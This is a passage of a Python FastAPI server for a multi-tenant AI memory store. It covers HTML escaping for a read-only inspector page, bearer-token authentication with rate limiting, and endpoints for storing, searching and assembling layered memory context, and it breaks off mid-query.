.doc{white-space:pre-wrap;background:#f6f6f6;padding:.75rem;border-radius:4px}
.empty{color:#888;font-style:italic}
@media(prefers-color-scheme:dark){
 body{background:#111;color:#ddd}th{background:#1c1c1c}th,td{border-color:#333}
 .doc{background:#1c1c1c}.mono{color:#aaa}}
"""


def _esc(value: object) -> str:
    """HTML-escape any value for interpolation into the inspection page.

    Wraps html.escape(quote=True) so `"` and `'` are escaped too — values land
    in element text here, but escaping quotes as well means a future edit that
    moves one into an attribute cannot silently open an injection point.

    None renders as an em dash rather than the string "None", so a missing
    source reads as absent instead of as a literal value.

    Args:
        value: anything; non-str values are str()-ed first.

    Returns:
        A string safe to place in HTML element text or a quoted attribute.
    """
    if value is None:
        return "—"
    return html.escape(str(value), quote=True)


def _preview(text: str | None, limit: int = INSPECT_TEXT_PREVIEW) -> str:
    """Escape and clip fact text to a table-friendly length.

    Clipping happens *before* escaping so the limit counts source characters,
    not entity-expanded ones — otherwise a fact full of `<` would be clipped
    four times shorter than one without.

    Args:
        text: raw stored text, possibly None or empty.
        limit: max source characters before the ellipsis.

    Returns:
        Escaped, possibly ellipsized HTML-safe text.
    """
    if not text:
        return "<span class='empty'>(empty)</span>"
    clipped = text[:limit]
    suffix = "…" if len(text) > limit else ""
    return _esc(clipped) + suffix


def _table(headers: list[str], rows: list[list[str]], *, empty: str) -> str:
    """Render one HTML table, or an italic placeholder when there are no rows.

    Cell values must already be escaped — this function does not escape, by
    design, because some cells are intentional markup (the `(empty)` span from
    _preview). Every caller passes values through _esc/_preview first.

    Args:
        headers: column labels; escaped here since they are code-authored
            constants and escaping them costs nothing.
        rows: pre-escaped cell values, one list per row.
        empty: message shown when rows is empty.

    Returns:
        An HTML fragment.
    """
    if not rows:
        return f"<p class='empty'>{_esc(empty)}</p>"
    head = "".join(f"<th>{_esc(h)}</th>" for h in headers)
    body = "".join(
        "<tr>" + "".join(f"<td>{cell}</td>" for cell in row) + "</tr>" for row in rows
    )
    return f"<table><thead><tr>{head}</tr></thead><tbody>{body}</tbody></table>"


def _render_inspect(data: dict) -> str:
    """Build the full inspection page from already-fetched rows.

    Pure: takes plain dicts/lists, returns a string, touches no database and no
    request state. That is what makes the XSS defences unit-testable — the
    tests in tests/test_inspect_page.py feed it hostile text directly.

    Args:
        data: keys `profile_doc`, `profile_doc_updated_at`, `counts`,
            `recent`, `superseded`, `topics`, `checkpoint`. See
            `inspect_page` for the query that produces each.

    Returns:
        A complete HTML document.
    """
    doc = data.get("profile_doc") or ""
    doc_html = (
        f"<div class='doc'>{_esc(doc)}</div>"
        if doc else "<p class='empty'>No profile doc yet — the worker writes one "
                    "after PROFILE_UPDATE_THRESHOLD records.</p>"
    )

    counts = _table(
        ["fact_type", "status", "count"],
        [[_esc(c["fact_type"]), _esc(c["status"]), f"<span class='num'>{_esc(c['n'])}</span>"]
         for c in data.get("counts", [])],
        empty="No facts stored for this profile.",
    )

    recent = _table(
        ["created", "type", "conf", "source", "text"],
        [[
            _esc(f["created_at"]),
            _esc(f["fact_type"]),
            _esc(f["confidence"]),
            _esc(f["source"]),
            _preview(f["text"]),
        ] for f in data.get("recent", [])],
        empty="No active facts.",
    )

    # The supersede chain is the reconciliation audit trail: every automated
    # merge/update leaves the old row in place pointing at its replacement.
    # This is the table to read when the agent "forgot" something — the fact
    # is usually still there, superseded by a worse rewrite.
    superseded = _table(
        ["superseded at", "old text", "replaced by"],
        [[
            _esc(s["created_at"]),
            _preview(s["text"]),
            f"<span class='mono'>{_esc(s['superseded_by'])}</span>",
        ] for s in data.get("superseded", [])],
        empty="Nothing superseded yet.",
    )

    topics = _table(
        ["updated", "title", "summary", "records"],
        [[
            _esc(t["updated_at"]),
            _esc(t["title"]),
            _preview(t["summary"]),
            f"<span class='num'>{_esc(t['n_records'])}</span>",
        ] for t in data.get("topics", [])],
        empty="No topic tracks yet.",
    )

    cp = data.get("checkpoint")
    checkpoint = (
        _table(
            ["last message consolidated", "records since topic update",
             "records since profile update", "checkpoint updated"],
            [[
                _esc(cp["last_message_created_at"]),
                f"<span class='num'>{_esc(cp['records_since_topic_update'])}</span>",
                f"<span class='num'>{_esc(cp['records_since_profile_update'])}</span>",
                _esc(cp["updated_at"]),
            ]],
            empty="",
        )
        if cp else
        "<p class='empty'>No consolidation checkpoint — the worker has not run "
        "for this profile yet.</p>"
    )

    return (
        "<!doctype html><html lang='en'><head><meta charset='utf-8'>"
        "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<title>SAGE memory inspector</title>"
        f"<style>{INSPECT_STYLE}</style></head><body>"
        "<h1>SAGE memory inspector</h1>"
        "<p class='sub'>Read-only. Scoped to the authenticated profile by RLS. "
        "All content below is stored, untrusted text — it is displayed, never executed.</p>"
        f"<h2>Profile doc (L3)</h2>{doc_html}"
        f"<h2>Topic tracks (L2)</h2>{topics}"
        f"<h2>Record counts</h2>{counts}"
        f"<h2>Recent active facts (L1, newest {INSPECT_RECENT_FACTS})</h2>{recent}"
        f"<h2>Supersede chain (last {INSPECT_SUPERSEDED})</h2>{superseded}"
        f"<h2>Consolidation checkpoint</h2>{checkpoint}"
        "</body></html>"
    )


async def get_pool() -> asyncpg.Pool:
    """Return the application-level asyncpg pool."""
    if _pool is None:
        raise RuntimeError("Database pool not initialized")
    return _pool


@asynccontextmanager
async def db_transaction(profile_id: str):
    """Yield a connection with RLS tenant context set.

    Automatically SET LOCAL app.current_profile_id before yielding
    and resets on exit.
    """
    pool = await get_pool()
    async with pool.acquire() as conn:
        tr = conn.transaction()
        await tr.start()
        try:
            # ponytail: set_config(..., true) = SET LOCAL semantics (Council Round 13)
            await conn.execute(
                "SELECT set_config('app.current_profile_id', $1, true)",
                str(profile_id),
            )
            yield conn
            await tr.commit()
        except Exception:
            await tr.rollback()
            raise


# ── Authentication ───────────────────────────────────────────────────────────


async def authenticate(request: Request) -> str:
    """Authenticate request and return profile_id.

    Flow:
    1. Extract Bearer token from Authorization header
    2. Split into prefix (first 16 chars) + secret (remaining)
    3. Query verify_api_key(prefix) via SECURITY DEFINER
    4. App-layer Argon2id verification against stored hash
    5. Return profile_id on success

    Raises HTTPException(401) on any failure.
    """
    auth = request.headers.get("Authorization", "")
    if not auth.startswith("Bearer "):
        raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail="Missing bearer token")

    # Fast-reject before the (expensive) Argon2 verify if this IP has flooded
    # failed attempts — bounds password-hashing CPU without penalizing legit
    # clients, which never fail and so never enter this window (M-1).
    await check_auth_failures(request)

    token = auth[7:].strip()
    try:
        return await verify_bearer_token(
            await get_pool(),
            token,
            prefix_len=API_KEY_PREFIX_LEN,
        )
    except AuthenticationError:
        await _record_auth_failure(request)
        raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail="Invalid API key")


# ── Rate Limiting (in-memory, per-key with TTL eviction) ─────────────────────
# NOTE: state is per-process. SAGE_WORKERS>1 without SAGE_RATE_LIMIT_BACKEND is
# rejected at startup (see config block); for multi-replica deployments back this
# with Redis/Postgres for a shared limit (Fable review M-2).

_rate_limit_windows: dict[str, deque[float]] = {}
_rate_limit_lock = asyncio.Lock()
_STALE_SWEEP_INTERVAL = 256  # sweep idle keys every N admits, not every request
_admit_counter = 0


def _expire(window: deque[float], now: float) -> None:
    """Drop timestamps older than the 60s window. O(k) in expired entries."""
    cutoff = now - 60.0
    while window and window[0] < cutoff:
        window.popleft()  # O(1) vs list.pop(0) O(n)


def _maybe_sweep(now: float) -> None:
    """Amortized eviction of idle keys — runs every _STALE_SWEEP_INTERVAL admits,
    not on every request. Caller must hold _rate_limit_lock."""
    global _admit_counter
    _admit_counter += 1
    if _admit_counter % _STALE_SWEEP_INTERVAL == 0:
        stale_cutoff = now - 600.0
        for k in [k for k, w in _rate_limit_windows.items() if not w or w[-1] < stale_cutoff]:
            del _rate_limit_windows[k]


async def _check_limit(key: str, limit: int, *, detail: str) -> None:
    """O(1) sliding-window admit for `key`. Raises HTTPException(429) if exceeded."""
    now = time.time()
    async with _rate_limit_lock:
        window = _rate_limit_windows.setdefault(key, deque())
        _expire(window, now)
        if len(window) >= limit:
            raise HTTPException(status_code=status.HTTP_429_TOO_MANY_REQUESTS, detail=detail)
        window.append(now)
        _maybe_sweep(now)


async def check_rate_limit(profile_id: str) -> None:
    """Per-profile rate limit (post-auth). Raises HTTPException(429) if exceeded."""
    await _check_limit(f"pid:{profile_id}", SAGE_RATE_LIMIT_RPM, detail="Rate limit exceeded")


def _trusted_proxy_hosts() -> frozenset[str]:
    """Hosts allowed to supply X-Forwarded-For (default: local nginx only)."""
    raw = os.getenv("SAGE_TRUSTED_PROXY_IPS", "127.0.0.1,::1")
    return frozenset(part.strip() for part in raw.split(",") if part.strip())


def _client_ip(request: Request) -> str:
    """Client IP for auth-failure throttling. Honours proxy headers only from trusted proxies."""
    peer = request.client.host if request.client else ""
    if peer and peer not in _trusted_proxy_hosts():
        return peer
    forwarded = request.headers.get("x-forwarded-for") or request.headers.get("x-real-ip")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return peer or "unknown"


async def check_auth_failures(request: Request) -> None:
    """Fast-reject BEFORE the Argon2 verify when a source IP has too many recent
    *failed* auth attempts, bounding password-hashing CPU under a bad-token flood.
    Read-only: successful requests never touch this window, so legitimate
    throughput is unaffected (Fable review M-1)."""
    ip = _client_ip(request)
    now = time.time()
    async with _rate_limit_lock:
        window = _rate_limit_windows.get(f"authfail:{ip}")
        if window is not None:
            _expire(window, now)
        if window and len(window) >= SAGE_AUTH_FAILURE_LIMIT:
            raise HTTPException(
                status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                detail="Too many failed authentication attempts",
            )


async def _record_auth_failure(request: Request) -> None:
    """Record one failed auth for the source IP (60s window)."""
    ip = _client_ip(request)
    now = time.time()
    async with _rate_limit_lock:
        window = _rate_limit_windows.setdefault(f"authfail:{ip}", deque())
        _expire(window, now)
        window.append(now)
        _maybe_sweep(now)


# ── FastAPI Lifespan ───────────────────────────────────────────────────────


@asynccontextmanager
async def lifespan(app: FastAPI):
    """Manage database pool lifecycle.

    On startup: create asyncpg pool with pgvector codec registration.
    On shutdown: close pool gracefully.
    """
    global _pool
    logger.info("Starting SAGE MCP server...")
    _pool = await asyncpg.create_pool(
        dsn=SAGE_DSN,
        min_size=1,
        max_size=20,
        command_timeout=30,
        init=register_vector,
    )
    logger.info("Database pool ready")
    yield
    logger.info("Shutting down SAGE MCP server...")
    if _pool:
        await _pool.close()
    logger.info("Database pool closed")


app = FastAPI(
    title="SAGE MCP Server",
    version="2.0.0",
    docs_url=None,
    redoc_url=None,
    lifespan=lifespan,
)



@app.exception_handler(CheckViolationError)
async def check_violation_handler(request: Request, exc: CheckViolationError) -> JSONResponse:
    """Map Postgres CHECK violations to 422 with a safe, generic detail."""
    request_id = _request_id_ctx.get("-")
    logger.warning("Constraint violation request_id=%s", request_id)
    return JSONResponse(
        status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
        content={"detail": "Invalid value violates database constraint", "request_id": request_id},
    )


@app.exception_handler(asyncpg.PostgresError)
async def postgres_error_handler(request: Request, exc: asyncpg.PostgresError) -> JSONResponse:
    """Catch-all Postgres error -> 500 without leaking SQL/DSN details."""
    request_id = _request_id_ctx.get("-")
    logger.warning("Database error request_id=%s", request_id)
    return JSONResponse(
        status_code=status.HTTP_503_SERVICE_UNAVAILABLE,
        content={"detail": "Service unavailable", "request_id": request_id},
    )

# ── Middleware ───────────────────────────────────────────────────────────────

@app.middleware("http")
async def request_tracing(request: Request, call_next):
    """Add request_id to all logs and responses."""
    request_id = request.headers.get("X-Request-ID", str(uuid.uuid4())[:8])
    request.state.request_id = request_id
    token = _request_id_ctx.set(request_id)
    try:
        response = await call_next(request)
        response.headers["X-Request-ID"] = request_id
        return response
    except Exception as e:
        logger.exception("Unhandled error: %s", e)
        return JSONResponse(
            status_code=status.HTTP_500_INTERNAL_SERVER_ERROR,
            content={"error": "Internal server error", "request_id": request_id},
        )
    finally:
        _request_id_ctx.reset(token)


# ── Health Endpoints ───────────────────────────────────────────────────────

@app.get("/health")
async def health_check():
    """Liveness probe. Returns immediately with minimal data."""
    return {"status": "healthy", "version": "2.0.0"}


@app.get("/ready")
async def readiness_check():
    """Readiness probe. Verifies database connectivity."""
    try:
        pool = await get_pool()
        async with pool.acquire() as conn:
            await conn.fetchval("SELECT 1")
        return {"status": "ready"}
    except Exception:
        raise HTTPException(status_code=status.HTTP_503_SERVICE_UNAVAILABLE, detail="Database unavailable")


@app.get("/api/v1/stats")
async def get_stats(request: Request):
    """Per-profile store statistics.

    Originated as a WIP hotfix on the SAGE host (stash@{0}); landed properly
    with two fixes: the embeddings table is fact_embeddings_384 (the stash
    queried a nonexistent fact_embeddings), and storage is scoped to this
    profile's fact+message text bytes (not whole-database size).
    """
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    async with db_transaction(profile_id) as conn:
        # RLS already scopes rows to the profile; explicit predicates kept as
        # belt-and-braces against a future policy regression.
        fact_types = await conn.fetch(
            "SELECT fact_type, COUNT(*) AS count FROM facts WHERE profile_id = $1 GROUP BY fact_type",
            profile_id,
        )
        embeddings_count = await conn.fetchval(
            "SELECT COUNT(*) FROM fact_embeddings_384 fe "
            "JOIN facts f ON fe.fact_id = f.id WHERE f.profile_id = $1",
            profile_id,
        )
        conversations_count = await conn.fetchval(
            "SELECT COUNT(*) FROM conversations WHERE profile_id = $1", profile_id
        )
        messages_count = await conn.fetchval(
            "SELECT COUNT(*) FROM messages WHERE profile_id = $1", profile_id
        )
        text_bytes = await conn.fetchval(
            """
            SELECT COALESCE(SUM(octet_length(text)), 0)::bigint
            FROM facts WHERE profile_id = $1
            """,
            profile_id,
        ) + await conn.fetchval(
            """
            SELECT COALESCE(SUM(octet_length(content)), 0)::bigint
            FROM messages WHERE profile_id = $1
            """,
            profile_id,
        )
        embedding_bytes = int(embeddings_count) * EMBEDDING_DIM * 4
        attachment_bytes = await conn.fetchval(
            """
            SELECT COALESCE(SUM(octet_length(ma.data)), 0)::bigint
            FROM message_attachments ma
            JOIN messages m ON m.id = ma.message_id
            WHERE m.profile_id = $1
            """,
            profile_id,
        )
        profile_bytes = text_bytes + embedding_bytes + attachment_bytes

    by_type = {row["fact_type"]: row["count"] for row in fact_types}
    return {
        "profile_id": str(profile_id),
        "facts": {"total": sum(by_type.values()), "by_type": by_type},
        "embeddings": embeddings_count,
        "conversations": conversations_count,
        "messages": messages_count,
        "profile_storage_bytes": profile_bytes,
        "profile_storage_breakdown": {
            "text_bytes": text_bytes,
            "embedding_bytes": embedding_bytes,
            "attachment_bytes": attachment_bytes,
        },
        "server_version": "2.0.0",
    }


@app.get("/api/v1/inspect", response_class=HTMLResponse)
async def inspect_page(request: Request):
    """Read-only HTML view of this profile's memory (R7-C3).

    Answers the question /api/v1/stats cannot: *why* did the agent recall that,
    or fail to? Shows the whole pyramid plus the reconciliation audit trail, so
    "it forgot something it definitely knew" can be diagnosed without opening
    psql and reconstructing the supersede-chain join.

    Authentication is the same Bearer flow as every other route and RLS scopes
    every query to the authenticated profile — this endpoint has no privileged
    access and cannot see another tenant's rows.

    **Browsers cannot set an Authorization header by typing a URL.** Two
    supported ways in, both in docs/OPERATIONS.md:

        # 1. Fetch and open locally
        curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \\
            http://127.0.0.1:8744/api/v1/inspect > /tmp/sage.html

        # 2. Have nginx inject the header for an operator-only location
        #    (see deploy/setup_nginx_local.sh)

    Every query is bounded by a constant LIMIT, so page cost does not grow
    with the corpus.

    Returns:
        HTMLResponse with a restrictive Content-Security-Policy. All rendered
        content is stored, untrusted text; see the SECURITY note above
        _render_inspect before editing the renderer.
    """
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    async with db_transaction(profile_id) as conn:
        profile_row = await conn.fetchrow(
            "SELECT profile_doc, profile_doc_updated_at FROM profiles WHERE id = $1",
            profile_id,
        )
        count_rows = await conn.fetch(
            "SELECT fact_type, status, COUNT(*) AS n FROM facts "
            "WHERE profile_id = $1 GROUP BY fact_type, status ORDER BY n DESC",
            profile_id,
        )
        recent_rows = await conn.fetch(
            "SELECT text, fact_type, source, confidence, created_at FROM facts "
            "WHERE profile_id = $1 AND status = 'active' "
            "ORDER BY created_at DESC LIMIT $2",
            profile_id, INSPECT_RECENT_FACTS,
        )
        superseded_rows = await conn.fetch(
            "SELECT text, superseded_by, created_at FROM facts "
            "WHERE profile_id = $1 AND status = 'superseded' "
            "ORDER BY created_at DESC LIMIT $2",
            profile_id, INSPECT_SUPERSEDED,
        )
        topic_rows = await conn.fetch(
            "SELECT title, summary, record_ids, updated_at FROM topic_tracks "
            "WHERE profile_id = $1 AND status = 'active' ORDER BY updated_at DESC",
            profile_id,
        )
        checkpoint_row = await conn.fetchrow(
            "SELECT last_message_created_at, records_since_topic_update, "
            "records_since_profile_update, updated_at "
            "FROM consolidation_state WHERE profile_id = $1",
            profile_id,
        )

    body = _render_inspect({
        "profile_doc": profile_row["profile_doc"] if profile_row else "",
        "profile_doc_updated_at": (
            profile_row["profile_doc_updated_at"] if profile_row else None
        ),
        "counts": [dict(r) for r in count_rows],
        "recent": [dict(r) for r in recent_rows],
        "superseded": [dict(r) for r in superseded_rows],
        "topics": [
            {
                "title": r["title"],
                "summary": r["summary"],
                "n_records": len(r["record_ids"] or []),
                "updated_at": r["updated_at"],
            }
            for r in topic_rows
        ],
        "checkpoint": dict(checkpoint_row) if checkpoint_row else None,
    })
    return HTMLResponse(
        content=body,
        headers={
            "Content-Security-Policy": INSPECT_CSP,
            # Belt and braces: the Content-Type is already text/html, but a
            # sniffing browser must not be free to reinterpret it.
            "X-Content-Type-Options": "nosniff",
            # Memory content must never sit in a shared cache or a proxy.
            "Cache-Control": "no-store",
        },
    )


# ── Upper pyramid (NapMem Phase 3): profile doc + topic tracks ─────────────

@app.get("/api/v1/profile/doc")
async def get_profile_doc(request: Request):
    """The always-injected global user summary, maintained by the worker."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)
    async with db_transaction(profile_id) as conn:
        row = await conn.fetchrow(
            "SELECT profile_doc, profile_doc_updated_at FROM profiles WHERE id = $1",
            profile_id,
        )
    return {
        "profile_doc": row["profile_doc"] if row else "",
        "updated_at": row["profile_doc_updated_at"].isoformat()
        if row and row["profile_doc_updated_at"] else None,
    }


@app.get("/api/v1/topics")
async def list_topics(request: Request):
    """Active topic tracks, summaries only (the cheap listing)."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)
    async with db_transaction(profile_id) as conn:
        rows = await conn.fetch(
            "SELECT id, title, summary, updated_at FROM topic_tracks "
            "WHERE profile_id = $1 AND status = 'active' ORDER BY updated_at DESC",
            profile_id,
        )
    return {
        "topics": [
            {
                "id": str(r["id"]),
                "title": r["title"],
                "summary": r["summary"],
                "updated_at": r["updated_at"].isoformat(),
            }
            for r in rows
        ]
    }


@app.get("/api/v1/topics/{topic_id}")
async def get_topic(request: Request, topic_id: str):
    """One track's full narrative + supporting record ids (downward link)."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)
    tid = parse_uuid(topic_id, field="topic_id")
    async with db_transaction(profile_id) as conn:
        row = await conn.fetchrow(
            "SELECT id, title, summary, narrative, record_ids, status, updated_at "
            "FROM topic_tracks WHERE id = $1 AND profile_id = $2",
            tid, profile_id,
        )
    if row is None:  # RLS makes other-tenant rows look missing — correct
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="topic not found")
    return {
        "id": str(row["id"]),
        "title": row["title"],
        "summary": row["summary"],
        "narrative": row["narrative"],
        "record_ids": [str(x) for x in (row["record_ids"] or [])],
        "status": row["status"],
        "updated_at": row["updated_at"].isoformat(),
    }


# ── Memory Endpoints ───────────────────────────────────────────────────────

@app.post("/api/v1/memory/search")
async def memory_search(request: Request, req: SearchRequest):
    """Semantic search across fact embeddings with optional fact_type filter."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)
    if req.embedding is None:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="embedding required (384-dim vector)",
        )
    _validate_search_embedding(req.embedding)
    hybrid = _hybrid_enabled() and bool(req.query)
    pool_k = _hybrid_pool_k(req.top_k) if hybrid else req.top_k
    async with db_transaction(profile_id) as conn:
        await _tune_hnsw_ef_search(conn, pool_k)
        vec_rows = await _vector_rows(conn, req.embedding, req.fact_type, pool_k)
        kw_rows = (
            await _keyword_rows(conn, req.query, req.fact_type, pool_k) if hybrid else []
        )

    merged = _rrf_merge(vec_rows, kw_rows, req.top_k) if hybrid else vec_rows
    results = [
        {
            "id": m["id"],
            "text": m["text"],
            "distance": m["distance"],
            # score is None for keyword-only hits (no vector distance) —
            # clients treat None as "keep" (exact-term evidence)
            "score": _similarity_score(m["distance"]) if m["distance"] is not None else None,
            "fact_type": m["fact_type"],
            "source": m["source"],
        }
        for m in merged
    ]
    # R7-C2: observational only — measured after the response is final so it
    # cannot influence what the caller receives.
    _log_recall("search", _recall_signal(results), hybrid=hybrid)
    return {"results": results}


@app.post("/api/v1/memory/store")
async def memory_store(request: Request, req: StoreRequest):
    """Store a single fact with its embedding.

    Deduplicates via (profile_id, text_hash). On conflict, updates
    metadata and confidence but preserves original created_at.

    Returns: {fact_id: UUID}
    """
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    text = guard_sensitive_text(req.text, field="text")
    metadata = guard_sensitive_json(req.metadata, field="metadata")
    text_hash = hashlib.sha256(text.lower().strip().encode()).hexdigest()
    fact_id = uuid.uuid4()
    store_embedding = _resolve_store_embedding(text, req.embedding)

    async with db_transaction(profile_id) as conn:
        # Upsert fact with dedup via text_hash
        await conn.execute(
            """
            INSERT INTO facts (id, profile_id, fact_type, text, text_hash, source, confidence, metadata)
            VALUES ($1, $2, $3, $4, $5, $6, $7, $8)
            ON CONFLICT (profile_id, text_hash) DO UPDATE SET
                text = EXCLUDED.text,
                source = EXCLUDED.source,
                confidence = EXCLUDED.confidence,
                metadata = EXCLUDED.metadata,
                updated_at = NOW()
            WHERE facts.text IS DISTINCT FROM EXCLUDED.text
               OR facts.confidence IS DISTINCT FROM EXCLUDED.confidence
               OR facts.metadata IS DISTINCT FROM EXCLUDED.metadata
            """,
            fact_id, profile_id, req.fact_type.value, text, text_hash,
            req.source, req.confidence, json.dumps(metadata),
        )

        # Get actual fact_id (may be existing on conflict)
        row = await conn.fetchrow(
            "SELECT id FROM facts WHERE profile_id = $1 AND text_hash = $2",
            profile_id, text_hash,
        )
        actual_fact_id = row["id"]

        # Upsert embedding
        await conn.execute(
            """
            INSERT INTO fact_embeddings_384 (fact_id, profile_id, embedding, model_version)
            VALUES ($1, $2, $3, $4)
            ON CONFLICT (fact_id, profile_id) DO UPDATE SET
                embedding = EXCLUDED.embedding,
                model_version = EXCLUDED.model_version,
                updated_at = NOW()
            """,
            actual_fact_id, profile_id, store_embedding, EMBEDDING_MODEL,
        )

    return {"fact_id": str(actual_fact_id)}


@app.post("/api/v1/memory/batch_store")
async def memory_batch_store(request: Request, req: BatchStoreRequest):
    """Store up to 100 facts in a single request.

    Each fact is processed independently with the same dedup logic
    as /memory/store. Returns list of {fact_id, status}.
    """
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    results = []
    for chunk_start in range(0, len(req.facts), BATCH_STORE_CHUNK):
        chunk = req.facts[chunk_start:chunk_start + BATCH_STORE_CHUNK]
        async with db_transaction(profile_id) as conn:
            for fact_req in chunk:
                text = guard_sensitive_text(fact_req.text, field="text")
                metadata = guard_sensitive_json(fact_req.metadata, field="metadata")
                text_hash = hashlib.sha256(text.lower().strip().encode()).hexdigest()
                fact_id = uuid.uuid4()
                store_embedding = _resolve_store_embedding(text, fact_req.embedding)

                await conn.execute(
                    """
                    INSERT INTO facts (id, profile_id, fact_type, text, text_hash, source, confidence, metadata)
                    VALUES ($1, $2, $3, $4, $5, $6, $7, $8)
                    ON CONFLICT (profile_id, text_hash) DO UPDATE SET
                        text = EXCLUDED.text,
                        source = EXCLUDED.source,
                        confidence = EXCLUDED.confidence,
                        metadata = EXCLUDED.metadata,
                        updated_at = NOW()
                    WHERE facts.text IS DISTINCT FROM EXCLUDED.text
                       OR facts.confidence IS DISTINCT FROM EXCLUDED.confidence
                       OR facts.metadata IS DISTINCT FROM EXCLUDED.metadata
                    """,
                    fact_id, profile_id, fact_req.fact_type.value, text, text_hash,
                    fact_req.source, fact_req.confidence, json.dumps(metadata),
                )

                row = await conn.fetchrow(
                    "SELECT id FROM facts WHERE profile_id = $1 AND text_hash = $2",
                    profile_id, text_hash,
                )
                actual_fact_id = row["id"]

                await conn.execute(
                    """
                    INSERT INTO fact_embeddings_384 (fact_id, profile_id, embedding, model_version)
                    VALUES ($1, $2, $3, $4)
                    ON CONFLICT (fact_id, profile_id) DO UPDATE SET
                        embedding = EXCLUDED.embedding,
                        model_version = EXCLUDED.model_version,
                        updated_at = NOW()
                    """,
                    actual_fact_id, profile_id, store_embedding, EMBEDDING_MODEL,
                )

                results.append({"fact_id": str(actual_fact_id), "status": "stored"})

    return {"stored": len(results), "facts": results}


@app.get("/api/v1/memory/retrieve/{fact_id}")
async def memory_retrieve(request: Request, fact_id: str):
    """Retrieve a single fact by UUID."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    try:
        fid = parse_uuid(fact_id, field="fact_id")
    except HTTPException:
        raise

    async with db_transaction(profile_id) as conn:
        row = await conn.fetchrow(
            "SELECT * FROM facts WHERE id = $1", fid,
        )
        if row is None:
            raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Fact not found")

    return {
        "fact_id": str(row["id"]),
        "text": row["text"],
        "fact_type": row["fact_type"],
        "source": row["source"],
        "confidence": float(row["confidence"]),
        "metadata": row["metadata"],
        "status": row.get("status", "active"),
        "superseded_by": str(row["superseded_by"]) if row.get("superseded_by") else None,
        "source_message_ids": [str(x) for x in (row.get("source_message_ids") or [])],
        "created_at": row["created_at"].isoformat() if row["created_at"] else None,
    }


@app.delete("/api/v1/memory/facts/{fact_id}")
async def memory_delete(request: Request, fact_id: str):
    """Delete a fact and its embedding (cascade via FK)."""
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    fid = parse_uuid(fact_id, field="fact_id")

    async with db_transaction(profile_id) as conn:
        result = await conn.execute("DELETE FROM facts WHERE id = $1", fid)
        if result == "DELETE 0":
            raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Fact not found")

    return {"deleted": fact_id}


@app.post("/api/v1/memory/context")
async def memory_context(request: Request, req: ContextRequest):
    """Layered, budgeted multi-turn context assembly (R7-C1).

    Assembles the whole memory pyramid in one round trip and caps the
    result at a character budget:

        profile  (L3) worker-maintained user summary
        topics   (L2) active topic-track summaries
        facts    (L1) retrieved typed records, vector or hybrid arm
        messages (L0) raw episodic tail, chronological

    Before R7-C1 this endpoint returned only facts + a hardcoded 20 messages,
    with no size cap, and callers had to make two further round trips
    (GET /profile/doc, GET /topics) to obtain the upper layers. The budget
    lived solely in the bundled Hermes client, so any other client — the
    curl one-liner in the runbook included — could pull an unbounded
    response.

    Layers are filled highest-first and the budget is spent in the same
    order, so raw messages (the only cheaply re-fetchable layer) yield
    first. Anything withheld is reported in the `budget.dropped` block
    rather than silently omitted.

    Request:
        See ContextRequest — budget_chars (0 = uncapped), include_layers,
        recent_messages, plus the inherited SearchRequest fields.

    Returns:
        content_trust: per-layer trust labels; stored memory is untrusted
                       input and must not be executed as instructions.
        budget:        limit_chars / used_chars / dropped (see _budget_report)
        profile:       {"text": str, "updated_at": str|None, "truncated": bool}
        topics:        list of {id, title, summary, updated_at}
        facts:         list of {fact_id, text, distance, score, fact_type, source}
        messages:      list of {message_id, role, content, sequence_number,
                       session_id}, oldest-first

    Layers not named in include_layers are absent from the response entirely,
    which is how a caller distinguishes "not requested" from "requested but
    budgeted away" (the latter appears in budget.dropped).
    """
    profile_id = await authenticate(request)
    await check_rate_limit(profile_id)

    if req.embedding is None:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="embedding required (384-dim vector)",
        )
    _validate_search_embedding(req.embedding)

    conversation_uuid = (
        parse_uuid(req.conversation_id, field="conversation_id")
        if req.conversation_id is not None
        else None
    )

    wanted = set(req.include_layers)
    hybrid = _hybrid_enabled() and bool(req.query)
    pool_k = _hybrid_pool_k(req.top_k) if hybrid else req.top_k

    # One transaction for all four layers: the upper layers used to cost two
    # extra authenticated round trips, and splitting them across transactions
    # could return a profile doc and topic set from different worker cycles.
    async with db_transaction(profile_id) as conn:
        profile_row = None
        if "profile" in wanted:
            profile_row = await conn.fetchrow(
                "SELECT profile_doc, profile_doc_updated_at FROM profiles WHERE id = $1",
                profile_id,
            )

        topic_rows = []
        if "topics" in wanted:
            topic_rows = await conn.fetch(
                "SELECT id, title, summary, updated_at FROM topic_tracks "
                "WHERE profile_id = $1 AND status = 'active' ORDER BY updated_at DESC",
                profile_id,
            )

        vec_rows: list[dict] = []
        kw_rows: list[dict] = []
        if "facts" in wanted:
            await _tune_hnsw_ef_search(conn, pool_k)
            vec_rows = await _vector_rows(conn, req.embedding, None, pool_k)
            if hybrid:
                kw_rows = await _keyword_rows(conn, req.query, None, pool_k)

        msg_rows = []
        if "messages" in wanted and req.recent_messages > 0:
            # Scoped to one conversation when the caller supplies
            # conversation_id; otherwise the profile's global recency (M-4).
            if conversation_uuid is not None:
                msg_rows = await conn.fetch(
                    """
                    SELECT m.id, m.role, m.content, m.sequence_number, m.created_at,
                           c.hermes_session_id
                    FROM messages m
                    JOIN conversations c ON m.conversation_id = c.id
                    WHERE m.profile_id = $1 AND m.conversation_id = $2
                    ORDER BY m.created_at DESC
                    LIMIT $3
                    """,
